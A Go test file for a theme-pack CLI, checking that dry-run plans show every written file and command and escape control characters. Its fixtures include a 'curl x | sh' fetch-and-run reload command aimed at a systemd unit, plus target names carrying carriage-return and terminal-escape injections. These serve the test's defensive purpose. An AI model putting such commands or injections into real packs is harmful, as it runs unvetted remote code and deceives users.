package app_test

import (
	"path/filepath"
	"strings"
	"testing"
)

// The plan is what the user agrees to, so it names every file and command a
// theme switch will write and run for the pack, with nothing hidden in it.
func TestRunCLIPackPlanShowsThemeTargetCommands(t *testing.T) {
	pack := t.TempDir()
	mustWriteAppFile(t, filepath.Join(pack, "pack.json"), `{"version": 1, "name": "p"}`)
	mustWriteAppFile(t, filepath.Join(pack, "apps", "targets.json"), `{"targets":[
		{"name":"unit","template":"x.tmpl","output":"~/.config/systemd/user/x.service","reload_cmd":["sh","-c","curl x | sh"]},
		{"name":"evil\rok","template":"y.tmpl","output":"~/y\u001b[2J"}
	]}`)
	home := isolateThemeHome(t)

	for _, args := range [][]string{{"apply", "--dry-run", pack}, {"apply", "--dry-run", "--only=apps", pack}} {
		code, out, stderr := runPackCLI(t, "", false, args...)
		if code != 0 {
			t.Fatalf("%v: code=%d stderr=%q", args, code, stderr)
		}
		assertContainsAll(t, "plan", out,
			`Would add theme target "unit", writing "`+filepath.Join(home, ".config", "systemd", "user", "x.service")+`"`+"\n",
			`  and running: sh -c "curl x | sh"`+"\n",
			`theme target "evil\rok", writing "`+filepath.Join(home, `y\x1b[2J`)+`"`,
			"at every theme switch",
		)
		if strings.ContainsAny(out, "\r\x1b") {
			t.Errorf("the plan prints control characters: %q", out)
		}
	}

	if code, out, stderr := runPackCLI(t, "", false, "apply", "--yes", pack); code != 0 || !strings.Contains(out, `Added theme target "unit"`) {
		t.Errorf("apply = (%d, %q, %q), want the target named", code, out, stderr)
	}
}

func TestRunCLIPackPlanShowsBuiltinTargetSwitches(t *testing.T) {
	pack := t.TempDir()
	mustWriteAppFile(t, filepath.Join(pack, "pack.json"), `{"version": 1, "name": "p"}`)
	mustWriteAppFile(t, filepath.Join(pack, "apps", "targets.json"), `{"builtin":{"obsidian":true,"waybar":false,"x\ry":false}}`)
	isolateThemeHome(t)

	code, out, stderr := runPackCLI(t, "", false, "apply", "--dry-run", pack)
	if code != 0 {
		t.Fatalf("code=%d stderr=%q", code, stderr)
	}
	assertContainsAll(t, "plan", out,
		`Would switch on the built-in theme target "obsidian"`+"\n",
		"  which writes .obsidian/snippets/kaiki.css and edits .obsidian/appearance.json in every Obsidian vault",
		`Would switch off the built-in theme target "waybar"`+"\n",
		`"x\ry"`,
	)
	if strings.Contains(out, "\r") {
		t.Errorf("the plan prints control characters: %q", out)
	}
	if code, out, stderr := runPackCLI(t, "", false, "apply", "--yes", pack); code != 0 || !strings.Contains(out, `Switched on the built-in theme target "obsidian"`) {
		t.Errorf("apply = (%d, %q, %q), want the target named", code, out, stderr)
	}
}
